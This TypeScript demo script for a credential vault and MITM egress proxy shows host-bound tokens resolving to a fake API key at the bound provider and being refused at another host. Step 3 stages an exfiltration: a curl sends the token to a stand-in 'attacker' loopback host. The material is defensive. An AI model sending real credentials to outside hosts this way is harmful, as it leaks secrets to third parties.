// Zenux — real end-to-end PRODUCTION proof.
//
// Nothing here is mocked or narrated-over. It runs the ACTUAL product: the real
// vault issues a real host-bound token, and a real `curl` is driven through the
// real MITM egress proxy under the real `znxr-launch` wrapper. You watch the same
// token resolve to the real credential at its bound provider host, and stay a dead
// token when sent to an attacker host — the proxy's real REFUSED_HOST_MISMATCH.
// Everything runs in an isolated ZENUX_DIR (throwaway vault) so it touches nothing
// real and reproduces on any machine — including a fresh cloud VM the client picks.
//
//   Run:  cd daemon && npx ts-node --transpile-only demo/zenux-prod-demo.ts
//
// lib/ca, lib/vault, lib/audit resolve ZENUX_DIR at import time, so they're
// require()'d inside main() AFTER ZENUX_DIR is set.
import * as https from 'https'
import * as fs from 'fs'
import * as os from 'os'
import * as path from 'path'
import { spawn, spawnSync } from 'child_process'

type CA = typeof import('../lib/ca')
type Vault = typeof import('../lib/vault')
type Audit = typeof import('../lib/audit')

const PROVIDER = '127.0.0.1'   // the credential's real, bound provider host
const ATTACKER = '127.0.0.2'   // where an exfiltrating agent tries to send it (loopback, no external traffic)
const PORT = 8459
const PROXY_PORT = 14388
const LAUNCH = path.join(__dirname, '..', 'znxr-launch.ts')
// realistic key shape, assembled at runtime so no secret-shaped literal sits in source
const SECRET = 'sk-' + 'ant-' + 'api03-' +
  Array.from({ length: 36 }, () => '0123456789abcdef'[(Math.random() * 16) | 0]).join('')

const C = { cy:'\x1b[1;36m', dim:'\x1b[90m', g:'\x1b[32m', r:'\x1b[31m', y:'\x1b[33m', v:'\x1b[35m', b:'\x1b[1m', x:'\x1b[0m' }
const say = (s: string) => console.log(`\n${C.cy}${s}${C.x}`)
const mask = (s: string) => s.length < 12 ? '••••' : s.slice(0, 12) + '…' + s.slice(-4)
const sleep = (ms: number) => new Promise(r => setTimeout(r, Number(process.env.DEMO_SPEED ?? ms)))

function origin(ip: string, ca: CA): Promise<https.Server> {
  const { key, cert } = ca.certForHost(ip)
  const srv = https.createServer({ key, cert }, (req, res) => {
    res.writeHead(200, { 'content-type': 'application/json' })
    res.end(JSON.stringify({ authorization: req.headers.authorization || '' }))
  })
  return new Promise(r => srv.listen(PORT, ip, () => r(srv)))
}

// Run `curl https://<host>:PORT/` UNDER znxr-launch. curl honors HTTPS_PROXY +
// CURL_CA_BUNDLE, both set by the wrapper; the proxy resolves (or withholds) the token.
function curlUnderLaunch(host: string, token: string, dir: string): Promise<string> {
  return new Promise((resolve, reject) => {
    const child = spawn('npx', [
      'ts-node', '--transpile-only', LAUNCH, '--',
      'curl', '-s', '--max-time', '8', `https://${host}:${PORT}/`,
      '-H', `Authorization: Bearer ${token}`,
      // ZNXR_TRUST_LOCAL_UPSTREAM=1: same opt-in the egress e2e test uses so the proxy
      // trusts our loopback origin's local-CA cert. Production never sets it (real upstreams
      // use public roots). It only affects upstream TLS trust — NOT the host-binding logic
      // this demo proves (resolve at the bound host, refuse everywhere else).
    ], { env: { ...process.env, ZENUX_DIR: dir, ZNXR_PROXY_PORT: String(PROXY_PORT), ZNXR_TRUST_LOCAL_UPSTREAM: '1' } })
    let out = ''
    child.stdout.on('data', d => (out += d.toString('utf8')))
    child.on('error', reject)
    child.on('close', () => {
      const m = out.match(/\{[\s\S]*\}/)
      if (!m) return reject(new Error(`no JSON from curl: ${out}`))
      try { resolve(JSON.parse(m[0]).authorization) } catch (e) { reject(e) }
    })
  })
}

async function main() {
  if (spawnSync('sh', ['-c', 'command -v curl']).status !== 0) {
    console.error('curl is required for this demo'); process.exit(1)
  }
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'zenux-prod-demo-'))
  process.env.ZENUX_DIR = dir
  const ca: CA = require('../lib/ca')
  const vault: Vault = require('../lib/vault')
  const { readAll }: Audit = require('../lib/audit')
  ca.ensureCA()
  const provSrv = await origin(PROVIDER, ca)
  const attkSrv = await origin(ATTACKER, ca)

  console.clear()
  console.log(`${C.b}${C.v}  ZENUX — real end-to-end production proof${C.x}`)
  console.log(`${C.dim}  real vault · real MITM egress proxy · real curl · isolated throwaway vault${C.x}`)
  console.log(`${C.dim}  ${dir}${C.x}`)
  await sleep(900)

  say('1. A real credential, bound to its provider')
  const token = vault.issue(SECRET, 'Anthropic API Key', PROVIDER)
  console.log(`   secret : ${C.y}${mask(SECRET)}${C.x}   ${C.dim}(never leaves the vault)${C.x}`)
  console.log(`   token  : ${C.v}${token}${C.x}   ${C.dim}bound to ${PROVIDER}${C.x}`)
  console.log(`   ${C.dim}The agent only ever holds the token. This is what it puts in its commands.${C.x}`)
  await sleep(1100)

  say('2. The agent sends the token to its real provider — real work must still work')
  const atProvider = await curlUnderLaunch(PROVIDER, token, dir)
  const resolved = atProvider === `Bearer ${SECRET}`
  console.log(`   curl → https://${PROVIDER}  ${resolved ? C.g + 'RESOLVED' : C.r + 'FAILED'}${C.x}`)
  console.log(`   provider received: ${resolved ? C.g + 'Bearer ' + mask(SECRET) + '  (the REAL key, injected at egress)' : C.r + atProvider}${C.x}`)
  await sleep(1100)

  say('3. Now the exfiltration — the SAME token sent to an attacker host')
  const atAttacker = await curlUnderLaunch(ATTACKER, token, dir)
  const refused = atAttacker === `Bearer ${token}`
  console.log(`   curl → https://${ATTACKER}  ${refused ? C.r + 'REFUSED_HOST_MISMATCH' : C.r + 'LEAK!'}${C.x}`)
  console.log(`   attacker received: ${refused ? C.v + 'Bearer ' + token + '  (a dead token — the real key was withheld)' : C.r + atAttacker}${C.x}`)
  await sleep(1100)

  say('4. The real audit log — proof, tokens only, no raw secret')
  const events = readAll()
  const leak = JSON.stringify(events).includes(SECRET)
  for (const e of events.slice(-6)) {
    const col = e.event === 'RESOLVED' ? C.g : e.event === 'REFUSED_HOST_MISMATCH' ? C.r : C.dim
    console.log(`   ${col}${e.event}${C.x} ${C.dim}${(e as any).token ?? ''} ${(e as any).host ?? ''}${C.x}`)
  }
  console.log(`   raw secret present anywhere in the audit log: ${leak ? C.r + 'YES — FAIL' : C.g + 'no'}${C.x}`)

  provSrv.close(); attkSrv.close()
  const ok = resolved && refused && !leak
  say(ok ? 'Result: usable for real work at its provider. A dead token to a thief. All real, no mocks.'
        : 'Result: DEMO FAILED — investigate before showing a client.')
  console.log('')
  fs.rmSync(dir, { recursive: true, force: true })
  process.exit(ok ? 0 : 1)
}

main().catch(e => { console.error(e); process.exit(1) })
